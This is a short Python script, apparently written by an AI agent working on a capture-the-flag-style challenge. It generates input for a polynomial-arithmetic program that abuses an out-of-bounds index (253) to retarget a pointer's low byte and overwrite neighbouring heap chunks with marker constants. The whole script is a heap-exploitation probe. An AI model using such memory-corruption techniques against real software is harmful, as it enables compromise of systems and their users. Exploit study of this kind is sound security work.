#!/usr/bin/env python3
from pathlib import Path

out = []

def add_poly(idx, deg, coeff):
    out.extend(["1", str(idx), str(deg)])
    for i in range(deg + 1):
        out.append(str(coeff if i == 0 else 0))

def mul(a, b):
    out.extend(["2", str(a), str(b)])

# idx0 length 16, idx2 length 17. Grow idx0 length to 240 for ptr253 low-byte retargeting.
add_poly(0, 15, 1)
add_poly(2, 16, 1)
for _ in range(14):
    mul(2, 0)

# Constant multiplier with recognizable effect.
add_poly(1, 0, 3)

# Controlled neighbor chunks with visible constants.
add_poly(3, 0, 0x11111111)
add_poly(4, 0, 0x22222222)
add_poly(5, 0, 0x33333333)
add_poly(6, 0, 0x44444444)

# Next allocation for OOB 253 should be low byte 0x10; final length update makes ptr253 low byte 0xf0.
mul(0, 253)

# Multiply through shifted ptr253 by constant 3. This should start near chunk253+0xe0 and cross forward.
mul(1, 253)

out.append("5")
Path("/work/solve/attempt-codex-01/adjacent_chunk_probe.in").write_text("\n".join(out) + "\n")
